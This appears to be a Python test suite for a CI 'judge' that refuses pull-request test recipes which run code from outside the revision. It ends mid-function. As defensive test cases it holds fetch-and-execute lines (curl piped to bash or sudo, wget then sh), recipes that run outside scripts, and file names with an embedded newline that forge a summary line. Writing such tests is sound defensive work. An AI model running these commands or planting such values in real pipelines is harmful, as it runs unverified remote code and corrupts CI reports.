            with self.subTest(case=name):
                self._assert_not_budgeted(self._ESCAPING_RECIPES[name])

    def test_a1_budget_keeps_executing_an_absolute_or_variable_path_failing(
        self,
    ) -> None:
        for name in ("exec_variable", "exec_absolute_direct"):
            with self.subTest(case=name):
                self._assert_not_budgeted(self._ESCAPING_RECIPES[name])

    def test_a1_budget_keeps_git_clone_then_make_failing(self) -> None:
        self._assert_not_budgeted(self._ESCAPING_RECIPES["git_clone_then_make"])

    def test_a1_budget_keeps_fetch_and_execute_failing(self) -> None:
        for name in ("curl_pipe_bash", "wget_pipe_sh"):
            with self.subTest(case=name):
                self._assert_not_budgeted(self._ESCAPING_RECIPES[name])

    def test_a1_budget_keeps_a_followed_script_escaping_failing(self) -> None:
        # The same provenance escapes one level down, in a script the phase
        # follows from inside the revision.
        for name, line in self._ESCAPING_RECIPES.items():
            with self.subTest(case=name):
                write(
                    self.root,
                    "ops/run-tests.sh",
                    "#!/usr/bin/env bash\nset -euo pipefail\n"
                    + line.replace("$(HOME)", "$HOME")
                    + "\n",
                )
                self._assert_not_budgeted("bash ops/run-tests.sh")

    def test_a1_guard_github_setup_shape_stays_budgeted_full(self) -> None:
        # Must stay green: a pinned install into the revision's own venv is
        # not a provenance escape, and .github's starter suite stays
        # BUDGETED_FULL exit 0 under a budget.
        setup = (
            'for tool in python3 node; do command -v "$$tool" >/dev/null; done; '
            "python3 -m venv .venv; "
            '.venv/bin/pip install --only-binary=:all: "pyyaml==6.0.2"'
        )
        shapes = {
            "setup_leaf": None,
            "setup_in_test_recipe": f"{setup}; bash ops/validate-starters.sh",
        }
        for name, test_recipe in shapes.items():
            with self.subTest(shape=name):
                _github_shape(self.root, budget=60)
                repo_mk = _repo_mk(test_recipe or "bash ops/validate-starters.sh")
                repo_mk = repo_mk.replace(
                    "repo-setup:\n\t@true", "repo-setup:\n\t" + setup
                )
                write(self.root, "Repo.mk", repo_mk)
                decision = judge(self.root)
                self.assertEqual("BUDGETED_FULL", decision.status, decision)
                self.assertEqual(0, decision.exit_code, decision)


class A1BudgetProvenanceRound3Tests(unittest.TestCase):
    """Campaign ci-core-analyze-01 audit A1 round 3 at 07c5b93.

    CTO ruling: a budget bounds time, never provenance. The provenance scan
    at 07c5b93 still lets each recipe below run or load code from outside the
    revision as BUDGETED_FULL exit 0. Only the budgeted path is asserted.
    """

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name) / "repo"
        self.root.mkdir()
        outside = Path(self._tmp.name) / "outside"
        outside.mkdir()
        (outside / "run.sh").write_text("pytest\n", encoding="utf-8")
        (self.root / "ops").mkdir()
        (self.root / "ops" / "dirlink").symlink_to(outside)
        write(self.root, "ops/ok.sh", "echo ok\n")

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def _assert_cases(self, cases: dict[str, tuple[str, str]]) -> None:
        for name, (recipe, prelude) in cases.items():
            with self.subTest(case=name):
                _consumer(self.root, prelude + _repo_mk(recipe), budget=60)
                decision = judge(self.root)
                self.assertNotEqual("BUDGETED_FULL", decision.status, decision)
                self.assertEqual(1, decision.exit_code, decision)

    def test_a1_budget_keeps_wrapped_outside_execution_failing(self) -> None:
        # timeout/stdbuf are not pass-through words; `nice -n 5` hides the
        # command behind the option value.
        self._assert_cases(
            {
                "timeout": ("timeout 60 bash ../outside/run.sh", ""),
                "nice_n": ("nice -n 5 bash ../outside/run.sh", ""),
                "stdbuf": ("stdbuf -oL bash ../outside/run.sh", ""),
            }
        )

    def test_a1_budget_keeps_fetch_and_execute_variants_failing(self) -> None:
        url = "https://example.invalid/x.sh"
        self._assert_cases(
            {
                "curl_tee_bash": (f"curl -s {url} | tee x.sh | bash", ""),
                "curl_sudo_E_bash": (f"curl -s {url} | sudo -E bash", ""),
                "curl_download_then_run": (
                    f"curl -so fetched.sh {url} && bash fetched.sh",
                    "",
                ),
                "wget_download_then_run": (f"wget -q {url} && sh x.sh", ""),
            }
        )

    def test_a1_budget_keeps_cd_into_a_symlink_leaving_the_revision_failing(
        self,
    ) -> None:
        # _leaves_revision is lexical; ops/dirlink resolves outside.
        self._assert_cases({"cd_symlink_dir": ("cd ops/dirlink && pytest", "")})

    def test_a1_budget_keeps_subshell_cd_outside_failing(self) -> None:
        self._assert_cases({"subshell_cd": ("(cd .. && pytest)", "")})

    def test_a1_budget_keeps_outside_code_piped_or_found_into_a_shell_failing(
        self,
    ) -> None:
        self._assert_cases(
            {
                "cat_pipe_bash": ("cat ../outside/run.sh | bash", ""),
                "python_c_run_path": (
                    'python3 -c "import runpy; '
                    "runpy.run_path('/opt/elsewhere/x.py')\"",
                    "",
                ),
                "find_exec_bash": (
                    "find .. -name run.sh -exec bash {} \\;",
                    "",
                ),
            }
        )

    def test_a1_budget_keeps_make_shell_function_outside_failing(self) -> None:
        # $(shell ...) runs when make reads the Makefile, before any recipe.
        self._assert_cases(
            {
                "shell_function": (
                    "bash ops/ok.sh",
                    "X := $(shell bash ../outside/run.sh)\n",
                )
            }
        )


class A1BudgetVariableRootedGuardTests(unittest.TestCase):
    """Guard (must stay green), CTO ruling "narrowed provenance rule".

    A path rooted at a variable other than HOME is undecidable for a static
    judge and is ordinary phase content under a budget: .github's suites run
    repository copies through $ORG_ROOT and $case_dir.
    """

    def test_a1_budget_admits_variable_rooted_repo_copies(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            _consumer(root, _repo_mk("bash ops/validate-starters.sh"), budget=60)
            write(
                root,
                "ops/validate-starters.sh",
                "#!/usr/bin/env bash\n"
                "set -euo pipefail\n"
                'ORG_ROOT="$(pwd)"\n'
                'case_dir="$(mktemp -d)"\n'
                'cp -R ops "$case_dir/"\n'
                'node "$ORG_ROOT/ops/x.js"\n'
                'bash "$case_dir/ops/y.sh"\n'
                "for t in tests/*.test.mjs; do\n"
                '  if node "$t"; then echo "ok $t"; fi\n'
                "done\n",
            )
            write(root, "ops/x.js", "console.log('x')\n")
            write(root, "ops/y.sh", "echo y\n")
            write(root, "tests/starter.test.mjs", "console.log('ok')\n")
            decision = judge(root)
            self.assertEqual("BUDGETED_FULL", decision.status, decision)
            self.assertEqual(0, decision.exit_code, decision)

    def test_a1_budget_admits_variable_rooted_node_and_vitest_in_the_recipe(
        self,
    ) -> None:
        # Narrowed rule: a path rooted at a variable other than HOME is
        # undecidable and accepted under a budget, in the recipe itself as in
        # a script it follows. The node/vitest classifiers word an unresolved
        # path "is not in the revision", which is not proof it is outside.
        recipes = (
            "node $${ORG_ROOT}/ops/x.js",
            "node $$case_dir/ops/x.js",
            "npx vitest run --config $$ORG_ROOT/vitest.config.mjs",
        )
        for recipe in recipes:
            with self.subTest(recipe=recipe):
                with tempfile.TemporaryDirectory() as tmp:
                    root = Path(tmp)
                    _consumer(root, _repo_mk(recipe), budget=60)
                    write(root, "ops/x.js", "console.log('x')\n")
                    decision = judge(root)
                    self.assertEqual("BUDGETED_FULL", decision.status, decision)
                    self.assertEqual(0, decision.exit_code, decision)


class A1BudgetGitNetworkTests(unittest.TestCase):
    """Campaign ci-core-analyze-01 audit A1, D3 decided STRICT by the master.

    Under a budget, git clone, fetch, pull and submodule in the judged phase
    (its recipes, make prerequisites and followed scripts) keep a failing
    verdict. Clone is covered above; this covers the rest.
    """

    def test_a1_budget_never_admits_git_network_operations(self) -> None:
        sha = "0123456789abcdef0123456789abcdef01234567"
        cases = {
            "fetch": ("git fetch origin main && pytest", None),
            "pull": ("git pull && pytest", None),
            "submodule": ("git submodule update --init && pytest", None),
            "fetch_in_followed_script": (
                "bash ops/fetch-composer.sh",
                "#!/usr/bin/env bash\n"
                "set -euo pipefail\n"
                'repo="$(mktemp -d)"\n'
                'git init -q "$repo"\n'
                f'git -C "$repo" fetch --depth 1 origin {sha}\n',
            ),
        }
        for name, (recipe, script) in cases.items():
            with self.subTest(case=name):
                with tempfile.TemporaryDirectory() as tmp:
                    root = Path(tmp)
                    _consumer(root, _repo_mk(recipe), budget=60)
                    if script is not None:
                        write(root, "ops/fetch-composer.sh", script)
                    decision = judge(root)
                    self.assertNotEqual("BUDGETED_FULL", decision.status, decision)
                    self.assertEqual(1, decision.exit_code, decision)


class A1BudgetHomeRootedVitestTests(unittest.TestCase):
    """Campaign ci-core-analyze-01 final audit A1 at 4d35a36 (D2c).

    A $HOME root is provably outside the revision. node keeps it failing under
    a budget; vitest's --config/--dir/--root with a HOME-rooted value still
    pass as BUDGETED_FULL (the ~ and absolute forms already fail).
    """

    def test_a1_budget_keeps_home_rooted_vitest_paths_failing(self) -> None:
        recipes = (
            "npx vitest run --config $$HOME/vitest.config.mjs",
            "npx vitest run --config $${HOME}/vitest.config.mjs",
            "npx vitest run --config ~/vitest.config.mjs",
            "npx vitest run --config /opt/vitest.config.mjs",
            "npx vitest run --dir $$HOME",
            "npx vitest run --root $$HOME",
        )
        for recipe in recipes:
            with self.subTest(recipe=recipe):
                with tempfile.TemporaryDirectory() as tmp:
                    root = Path(tmp)
                    _consumer(root, _repo_mk(recipe), budget=60)
                    decision = judge(root)
                    self.assertNotEqual("BUDGETED_FULL", decision.status, decision)
                    self.assertEqual(1, decision.exit_code, decision)


class A1BudgetRunnerLauncherTests(unittest.TestCase):
    """Campaign ci-core-analyze-01 final audit A1 round 7 at a4a592f (D2c).

    55b2095 fails a test runner's outside path options (-c, --rootdir, ...)
    when pytest is the command word or behind a node launcher, but not when
    the same pytest runs as `python -m pytest` or `uv run pytest`.
    """

    def test_a1_budget_keeps_outside_runner_options_failing_behind_python_m(
        self,
    ) -> None:
        recipes = (
            "pytest -c ../outside/pytest.ini tests",
            "python -m pytest -c $$HOME/pytest.ini tests",
            "python3 -m pytest --rootdir=$$HOME tests",
            "python3 -m pytest -c ../outside/pytest.ini tests",
            "uv run pytest -c /opt/pytest.ini tests",
        )
        for recipe in recipes:
            with self.subTest(recipe=recipe):
                with tempfile.TemporaryDirectory() as tmp:
                    root = Path(tmp)
                    _consumer(root, _repo_mk(recipe), budget=60)
                    bounded_test(root)
                    decision = judge(root)
                    self.assertNotEqual("BUDGETED_FULL", decision.status, decision)
                    self.assertEqual(1, decision.exit_code, decision)

    def test_a1_guard_inside_runner_options_stay_budgeted_full(self) -> None:
        recipes = (
            "python -m pytest -c pytest.ini tests",
            "uv run pytest -rA tests",
            "python3 -m pytest --rootdir=$$ORG_ROOT tests",
        )
        for recipe in recipes:
            with self.subTest(recipe=recipe):
                with tempfile.TemporaryDirectory() as tmp:
                    root = Path(tmp)
                    _consumer(root, _repo_mk(recipe), budget=60)
                    bounded_test(root)
                    write(root, "pytest.ini", "[pytest]\n")
                    decision = judge(root)
                    self.assertEqual("BUDGETED_FULL", decision.status, decision)
                    self.assertEqual(0, decision.exit_code, decision)


# Audit A1 round 8: the runner-option provenance class, swept in one matrix.
# (runner invocation, its path-valued options, the launchers that run it)
_A1_PY_PREFIXES = (
    "",
    "uv run ",
    "poetry run ",
    "pipenv run ",
    "env ",
    "timeout 60 ",
    "nice -n 5 ",
    "stdbuf -oL ",
    "sudo ",
)
_A1_NODE_PREFIXES = (
    "",
    "npx ",
    "npx --yes ",
    "pnpm exec ",
    "yarn ",
    "bunx ",
    "env ",
    "timeout 60 ",
    "nice -n 5 ",
    "stdbuf -oL ",
    "sudo ",
)
_A1_WRAPPERS = ("", "env ", "timeout 60 ", "nice -n 5 ", "stdbuf -oL ", "sudo ")
_A1_RUNNERS = (
    # name, invocations, prefixes, (long options), (short options)
    (
        "pytest",
        ("pytest", "python -m pytest", "python3 -m pytest"),
        _A1_PY_PREFIXES,
        ("--config-file", "--rootdir", "--confcutdir"),
        ("-c",),
    ),
    ("pytest-uvx", ("uvx pytest",), ("",), ("--config-file", "--rootdir"), ("-c",)),
    (
        "unittest",
        ("python -m unittest discover", "python3 -m unittest discover"),
        _A1_PY_PREFIXES,
        ("--start-directory", "--top-level-directory"),
        ("-s", "-t"),
    ),
    (
        "vitest",
        ("vitest run",),
        _A1_NODE_PREFIXES,
        ("--config", "--dir", "--root"),
        ("-c", "-r"),
    ),
    (
        "jest",
        ("jest",),
        _A1_NODE_PREFIXES,
        ("--config", "--rootDir", "--roots"),
        ("-c",),
    ),
    (
        "mocha",
        ("mocha",),
        _A1_NODE_PREFIXES,
        ("--config", "--require", "--file"),
        ("-r",),
    ),
    ("node-test", ("node --test",), _A1_WRAPPERS, ("--require", "--import"), ("-r",)),
)
# Values that provably leave the revision (D2c) and guard values that do not.
_A1_OUTSIDE_VALUES = (
    "$$HOME/x.cfg",
    "$${HOME}/x.cfg",
    "$(HOME)/x.cfg",
    "~/x.cfg",
    "/opt/elsewhere/x.cfg",
    "../outside/x.cfg",
)
_A1_INSIDE_VALUES = ("cfg/x.cfg", "$$ORG_ROOT/x.cfg")


def _a1_matrix_cells() -> list[tuple[str, bool]]:
    cells: list[tuple[str, bool]] = []
    for _name, invocations, prefixes, longs, shorts in _A1_RUNNERS:
        for invocation in invocations:
            for prefix in prefixes:
                for value in _A1_OUTSIDE_VALUES + _A1_INSIDE_VALUES:
                    outside = value in _A1_OUTSIDE_VALUES
                    forms = [f"{o} {value}" for o in longs + shorts]
                    forms += [f"{o}={value}" for o in longs]
                    for form in forms:
                        cells.append((f"{prefix}{invocation} {form}", outside))
    return cells


class A1RunnerOptionProvenanceMatrixTests(unittest.TestCase):
    """Campaign ci-core-analyze-01 audit A1 round 8 at 32460e9 (D2c, crit. 15/16).

    Every runner the judge classifies x every launcher or wrapper that runs it
    x every path-valued option (`--opt value`, `--opt=value`, short `-o value`)
    x value. Under a budget an outside value ($HOME roots, ~, absolute, literal
    ..) must fail; an in-revision or $ORG_ROOT value must stay BUDGETED_FULL.
    The assertion lists every wrong cell.
    """

    def test_a1_runner_option_provenance_matrix(self) -> None:
        wrong: list[str] = []
        cells = _a1_matrix_cells()
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            bounded_test(root)
            write(root, "cfg/x.cfg", "\n")
            for recipe, outside in cells:
                _consumer(root, _repo_mk(recipe), budget=60)
                decision = judge(root)
                if outside:
                    ok = decision.status != "BUDGETED_FULL" and decision.exit_code == 1
                else:
                    ok = decision.status == "BUDGETED_FULL" and decision.exit_code == 0
                if not ok:
                    expect = "fail" if outside else "BUDGETED_FULL"
                    wrong.append(f"{recipe!r}: want {expect}, got {decision.status}")
        self.assertGreater(len(cells), 1000)
        self.assertEqual([], wrong, f"{len(wrong)}/{len(cells)} wrong cells")


# --- Audit of PR #419 (DEEP-GUARD): a declaration is one summary line. Since
# 159f5e3 the changed paths are verbatim (`git diff -z`), so a path may hold a
# newline or a carriage return. declare_selection interpolates paths (in the
# file list and in the full-set reason) into the line it appends to Analyze's
# job summary and prints to the log, so one crafted file name adds lines of
# its own, e.g. a forged "- CodeQL python base: reused from run 1" or a second
# declaration. Spec section 3: PEG writes "One line". Auditor-authored; the
# builder fixes declare_selection, not this test.
class AuditDeclarationIsOneLineTests(unittest.TestCase):
    FORGED = "- CodeQL python base: reused from run 1"

    def test_a_path_with_a_line_break_never_adds_a_summary_line(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "tests" / "integration").mkdir(parents=True)
            cases = {
                "selected": f"tests/integration/test_a.py\n{self.FORGED}\nb_test.py",
                "full-set reason": f"tests/integration/helper\n{self.FORGED}",
                "carriage return": f"tests/integration/test_b.py\r{self.FORGED}",
            }
            for label, path in cases.items():
                with self.subTest(case=label):
                    if label == "selected":
                        target = root / path
                        target.parent.mkdir(parents=True, exist_ok=True)
                        target.write_text("def test_x():\n    pass\n", encoding="utf-8")
                    line = guard.declare_selection(
                        root, ("ci.yml:j:s", "tests/integration", (), ()), [path]
                    )
                    self.assertNotIn("\n", line)
                    self.assertNotIn("\r", line)
                    self.assertEqual(1, line.count(guard.DEEP_NOT_RUN), line)


if __name__ == "__main__":
    unittest.main()


# --- DEEP-GUARD: a declared changed-file selection ---------------------------


def selection_step(
    command: str = "python -m pytest tests/integration -p no:xdist --timeout=300",
    **env: str,
) -> str:
    declared = {"L9_PR_SELECTION": "changed-files", **env}
    lines = "".join(
        f"          {key}: {json.dumps(value)}\n" for key, value in declared.items()
    )
    return workflow(
        "  changed-integration:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - name: Run the changed integration tests\n"
        "        env:\n" + lines + f"        run: {command}\n"
    )


class DeclaredSelectionTests(unittest.TestCase):
    """DEEP-GUARD (docs/campaigns/ci-core-analyze-01/lanes/DEEP-GUARD.md)."""

    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        bounded_test(self.root)
        for name in ("test_api.py", "test_seam.py", "test_store_pg.py"):
            write(self.root, f"tests/integration/{name}", "def test_ok():\n    pass\n")
        write(self.root, "tests/integration/conftest.py", "")

    def declared(self, changed: tuple[str, ...], **env: str) -> guard.GuardDecision:
        write(self.root, ".github/workflows/ci.yml", selection_step(**env))
        return judge(self.root, changed_files=changed)

    def test_the_selection_is_declared_exactly_and_never_as_full_coverage(
        self,
    ) -> None:
        decision = self.declared(
            (
                "tests/integration/test_api.py",
                "tests/integration/test_store_pg.py",
                "tests/integration/test_gone.py",
                "app/engine.py",
            ),
            L9_PR_SELECTION_EXCLUDE="tests/integration/*_pg.py",
        )
        self.assertEqual("BOUNDED_FAST", decision.status)
        self.assertEqual(0, decision.exit_code)
        [line] = decision.declarations
        self.assertIn(
            "changed under `tests/integration`: 1 file(s): `tests/integration/test_api.py`",
            line,
        )
        self.assertIn("deleted, not run: `tests/integration/test_gone.py`", line)
        self.assertNotIn("test_store_pg.py", line)
        self.assertTrue(line.endswith(guard.DEEP_NOT_RUN))
        self.assertIn(
            "ci.yml:changed-integration:Run the changed integration tests", line
        )

    def test_an_engine_only_change_selects_nothing(self) -> None:
        decision = self.declared(("app/engine.py",))
        self.assertEqual("BOUNDED_FAST", decision.status)
        [line] = decision.declarations
        self.assertIn("0 file(s): none", line)
        self.assertIn(guard.DEEP_NOT_RUN, line)

    def test_a_shared_fixture_or_declared_path_selects_the_full_set(self) -> None:
        for changed, env, reason in (
            (("tests/integration/conftest.py",), {}, "is not a test file under"),
            (
                ("tests/conftest.py",),
                {"L9_PR_SELECTION_FULL_ON": "tests/conftest.py uv.lock"},
                "matches L9_PR_SELECTION_FULL_ON",
            ),
            (
                ("tools/deps/install_locked.sh",),
                {"L9_PR_SELECTION_FULL_ON": "tools/deps/**"},
                "matches L9_PR_SELECTION_FULL_ON",
            ),
        ):
            with self.subTest(changed=changed):
                decision = self.declared(
                    changed, L9_PR_SELECTION_EXCLUDE="tests/integration/*_pg.py", **env
                )
                [line] = decision.declarations
                self.assertIn("full under `tests/integration`: 2 file(s)", line)
                self.assertIn(reason, line)
                self.assertNotIn("test_store_pg.py", line)

    def test_a_declaration_needs_one_literal_directory(self) -> None:
        for command in (
            "python -m pytest tests/integration/test_api.py",
            "python -m pytest tests/integration tests/unit",
            "python -m pytest tests",
            "python -m pytest $SELECTED",
            "echo nothing",
        ):
            with self.subTest(command=command):
                write(self.root, ".github/workflows/ci.yml", selection_step(command))
                decision = judge(self.root, changed_files=("app/engine.py",))
                self.assertNotEqual(0, decision.exit_code)
                self.assertEqual((), decision.declarations)

    def test_an_unknown_or_partial_declaration_fails_closed(self) -> None:
        write(
            self.root,
            ".github/workflows/ci.yml",
            selection_step().replace('"changed-files"', '"all"'),
        )
        self.assertEqual("UNKNOWN_SCRIPT", judge(self.root).status)
        write(
            self.root,
            ".github/workflows/ci.yml",
            selection_step().replace(
                "L9_PR_SELECTION:", "L9_PR_SELECTION_EXCLUDE: x\n          OTHER:"
            ),
        )
        self.assertEqual("UNKNOWN_SCRIPT", judge(self.root).status)
        write(
            self.root,
            ".github/workflows/ci.yml",
            selection_step(L9_PR_SELECTION_FULL_ON="../outside.py"),
        )
        self.assertEqual("UNKNOWN_SCRIPT", judge(self.root).status)

    def test_no_declaration_leaves_the_judgement_unchanged(self) -> None:
        write(
            self.root,
            ".github/workflows/ci.yml",
            workflow(
                "  integration:\n"
                "    runs-on: ubuntu-latest\n"
                "    steps:\n"
                "      - run: python -m pytest tests/integration\n"
            ),
        )
        decision = judge(self.root, changed_files=("tests/integration/test_api.py",))
        self.assertEqual("BOUNDED_FAST", decision.status)
        self.assertEqual((), decision.declarations)

    def test_main_writes_the_declaration_to_the_job_summary_only_when_declared(
        self,
    ) -> None:
        git = ["git", "-C", str(self.root)]
        identity = {
            **os.environ,
            "GIT_AUTHOR_NAME": "t",
            "GIT_AUTHOR_EMAIL": "t@example.invalid",
            "GIT_COMMITTER_NAME": "t",
            "GIT_COMMITTER_EMAIL": "t@example.invalid",
        }
        for declared, expected in ((True, 1), (False, 0)):
            with self.subTest(declared=declared):
                write(
                    self.root,
                    "tests/integration/test_api.py",
                    "def test_ok():\n    pass\n",
                )
                write(
                    self.root,
                    ".github/workflows/ci.yml",
                    selection_step()
                    if declared
                    else workflow(
                        "  t:\n    runs-on: ubuntu-latest\n    steps:\n"
                        "      - run: python -m pytest tests/unit\n"
                    ),
                )
                subprocess.run(
                    [*git, "init", "-q", "-b", "main"], check=True, env=identity
                )
                subprocess.run([*git, "add", "-A"], check=True, env=identity)
                subprocess.run(
                    [*git, "commit", "-qm", "base"], check=True, env=identity
                )
                base = subprocess.run(
                    [*git, "rev-parse", "HEAD"],
                    check=True,
                    capture_output=True,
                    text=True,
                ).stdout.strip()
                subprocess.run(
                    [*git, "switch", "-qc", f"pr{expected}"], check=True, env=identity
                )
                write(
                    self.root,
                    "tests/integration/test_api.py",
                    "def test_ok():\n    assert 1\n",
                )
                subprocess.run([*git, "commit", "-qam", "pr"], check=True, env=identity)
                subprocess.run(
                    [*git, "switch", "-q", "--detach", base], check=True, env=identity
                )
                subprocess.run(
                    [*git, "merge", "-q", "--no-ff", f"pr{expected}", "-m", "merge"],
                    check=True,
                    env=identity,
                )
                summary = self.root.parent / f"summary-{expected}.md"
                summary.write_text("", encoding="utf-8")
                completed = subprocess.run(
                    [sys.executable, str(GUARD_SOURCE)],
                    env={
                        **os.environ,
                        "GH_EVENT": "pull_request",
                        "GUARD_WORKSPACE": str(self.root),
                        "GITHUB_STEP_SUMMARY": str(summary),
                    },
                    capture_output=True,
                    text=True,
                    check=False,
                )
                self.assertEqual(0, completed.returncode, completed.stderr)
                text = summary.read_text(encoding="utf-8")
                self.assertEqual(expected, text.count(guard.DEEP_NOT_RUN), text)
                if declared:
                    self.assertIn("`tests/integration/test_api.py`", text)
                subprocess.run(["rm", "-rf", str(self.root / ".git")], check=True)


# ── Content-pinned tool outside the revision (#287, CORE-JUDGE) ─────────────
# Pull-request expense judge: a content-pinned tool outside the revision.
#
# Quantum-L9/.github issue #287 (lane CORE-JUDGE, campaign
# pec-hardening-2026-12). At ``.github`` ``d0d2927`` the judge printed::
#
#     UNKNOWN_SCRIPT script escapes the revision /tmp/download-actionlint.bash
#
# for a lint workflow step that downloads actionlint's pinned installer,
# verifies its SHA-256 under ``set -euo pipefail`` and runs it. ``_follow_path``
# reported every script outside the revision as unknown, in any context. The
# correction decides exactly one more shape: outside a test recipe, a script
# whose name does not say test, whose bytes the same script checked against a
# literal SHA-256 under errexit before running them, with nothing rewriting the
# path in between. Everything else outside the revision stays
# ``UNKNOWN_SCRIPT``, and a budget still refuses it in the test phase.
#
# A static verdict is not a hosted test receipt.
ESCAPE = "UNKNOWN_SCRIPT script escapes the revision"
DIGEST = "72fa3e45ac20f3c3a512d6747b4fcf719e21f890e8c43e78d48a41fdfb900c4e"
URL = (
    "https://raw.githubusercontent.com/rhysd/actionlint/"
    "914e7df21a07ef503a81201c76d2b11c789d3fca/scripts/download-actionlint.bash"
)

# Verbatim: the step of `.github/workflows/actionlint.yml` at `.github`
# d0d292721046cc5e6e5083ee798aa652728d9af1, the tree issue #287 reports.
ACTIONLINT_287 = (
    "set -euo pipefail\n"
    "curl -sSf -o /tmp/download-actionlint.bash \\\n"
    f'  "{URL}"\n'
    f'echo "{DIGEST}  /tmp/download-actionlint.bash" | sha256sum -c -\n'
    "bash /tmp/download-actionlint.bash 1.7.12\n"
)

# Verbatim: the `.github` d0d2927 starter loop shape the existing budget
# fixture also carries (`if node "$t"; then`).
STARTER_SCRIPT = (
    "#!/usr/bin/env bash\n"
    "set -euo pipefail\n"
    "fail=0\n"
    "for t in tests/*.test.mjs; do\n"
    '  if node "$t"; then\n'
    '    echo "ok $t"\n'
    "  else\n"
    "    fail=1\n"
    "  fi\n"
    "done\n"
    'exit "$fail"\n'
)


def step_workflow(*runs: str, name: str = "actionlint") -> str:
    """A pull-request workflow whose one job runs ``runs`` as separate steps."""

    lines = [
        f"name: {name}",
        "on:",
        "  pull_request:",
        "jobs:",
        "  lint:",
        "    steps:",
    ]
    for index, run in enumerate(runs):
        lines.append(f"      - name: step {index}")
        lines.append("        run: |")
        lines.extend("          " + line for line in run.splitlines())
    return "\n".join(lines) + "\n"


def bounded_suite(root: Path) -> None:
    """A bounded test step, so a verdict is not decided by an empty selection."""

    write(root, "tests/unit/test_a.py", "def test_ok():\n    assert True\n")
    write(
        root,
        ".github/workflows/ci.yml",
        "name: CI\non:\n  pull_request:\njobs:\n  fast:\n    steps:\n"
        "      - run: pytest tests/unit/test_a.py\n",
    )


def repo_mk(test_recipe: str) -> str:
    lines = [".PHONY: repo-setup repo-validate repo-check repo-test", ""]
    for leaf in ("repo-setup", "repo-validate", "repo-check"):
        lines += [f"{leaf}:", "\t@true", ""]
    lines.append("repo-test:")
    lines += ["\t" + line for line in test_recipe.splitlines()]
    return "\n".join(lines) + "\n"


def make_v1_consumer(root: Path, test_recipe: str, budget: int | None) -> None:
    (root / "Makefile").write_bytes(MAKE_V1.read_bytes())
    write(root, "Repo.mk", repo_mk(test_recipe))
    contract: dict[str, object] = {
        "schema": "l9.repo-execution/v2",
        "facade": "make-v1",
        "required_phases": ["setup", "validate", "check", "test"],
    }
    if budget is not None:
        contract["pr_test_budget_seconds"] = budget
    write(root, ".l9/repo-workflow.json", json.dumps(contract) + "\n")


def escapes(decision: guard.GuardDecision) -> list[str]:
    return [finding for finding in decision.findings if finding.startswith(ESCAPE)]


class _Tree(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def assert_refused(self, decision: guard.GuardDecision, detail: str) -> None:
        self.assertEqual("UNKNOWN_SCRIPT", decision.status, decision.findings)
        self.assertEqual(1, decision.exit_code)
        self.assertIn(detail, decision.findings)


class Issue287Classifies(_Tree):
    """The previously rejected legitimate shape now classifies."""

    def test_verbatim_287_step_is_a_pinned_tool(self) -> None:
        bounded_suite(self.root)
        write(
            self.root, ".github/workflows/actionlint.yml", step_workflow(ACTIONLINT_287)
        )
        decision = judge(self.root)
        self.assertEqual([], escapes(decision))
        self.assertEqual("BOUNDED_FAST", decision.status, decision.findings)
        self.assertEqual(0, decision.exit_code)

    def test_287_shape_with_a_budget_is_budgeted_full(self) -> None:
        # The make-v1 `.github` shape (repo-test runs the starter loop) under
        # a declared budget, beside the verbatim actionlint step: the only
        # finding the judge printed besides the budget was the escape.
        make_v1_consumer(self.root, "bash ops/validate-starters.sh", 60)
        write(self.root, "ops/validate-starters.sh", STARTER_SCRIPT)
        write(self.root, "tests/starter.test.mjs", "console.log('ok')\n")
        write(
            self.root, ".github/workflows/actionlint.yml", step_workflow(ACTIONLINT_287)
        )
        decision = judge(self.root)
        self.assertEqual("BUDGETED_FULL", decision.status, decision.findings)
        self.assertEqual(0, decision.exit_code)
        self.assertEqual(
            ("BUDGETED_FULL make test runs under pr_test_budget_seconds=60",),
            decision.findings,
        )

    def test_equivalent_pin_spellings_classify(self) -> None:
        bounded_suite(self.root)
        spellings = (
            f"printf '{DIGEST}  /tmp/t.bash' | sha256sum --check",
            f'echo "{DIGEST} */tmp/t.bash" | sha256sum --strict -c -',
            f'echo "{DIGEST}  /tmp/t.bash" | shasum -a 256 -c',
        )
        for spelling in spellings:
            with self.subTest(spelling=spelling):
                write(
                    self.root,
                    ".github/workflows/actionlint.yml",
                    step_workflow(
                        "set -o errexit\n"
                        f"curl -sSf -o /tmp/t.bash {URL}\n"
                        f"{spelling}\n"
                        "chmod +x /tmp/t.bash\n"
                        "bash /tmp/t.bash 1.7.12\n"
                    ),
                )
                self.assertEqual([], escapes(judge(self.root)))


class OutsideCodeStaysRefused(_Tree):
    """Adversarial negatives: each is UNKNOWN_SCRIPT before and after."""

    def refused_step(self, run: str, token: str = "/tmp/t.bash") -> None:
        bounded_suite(self.root)
        write(self.root, ".github/workflows/actionlint.yml", step_workflow(run))
        self.assert_refused(judge(self.root), f"{ESCAPE} {token}")

    def test_unknown_downloaded_script(self) -> None:
        self.refused_step(
            f"set -euo pipefail\ncurl -sSf -o /tmp/t.bash {URL}\nbash /tmp/t.bash\n"
        )

    def test_pin_without_errexit_does_not_stop_the_run(self) -> None:
        self.refused_step(
            f"curl -sSf -o /tmp/t.bash {URL}\n"
            f'echo "{DIGEST}  /tmp/t.bash" | sha256sum -c -\n'
            "bash /tmp/t.bash\n"
        )

    def test_errexit_turned_off_drops_the_pin(self) -> None:
        for off in ("set +e", "set +o errexit", "set +eu"):
            with self.subTest(off=off):
                self.refused_step(
                    "set -euo pipefail\n"
                    f'echo "{DIGEST}  /tmp/t.bash" | sha256sum -c -\n'
                    f"{off}\n"
                    "bash /tmp/t.bash\n"
                )

    def test_masked_check_pins_nothing(self) -> None:
        self.refused_step(
            "set -euo pipefail\n"
            f'echo "{DIGEST}  /tmp/t.bash" | sha256sum -c - || true\n'
            "bash /tmp/t.bash\n"
        )

    def test_pin_of_another_path(self) -> None:
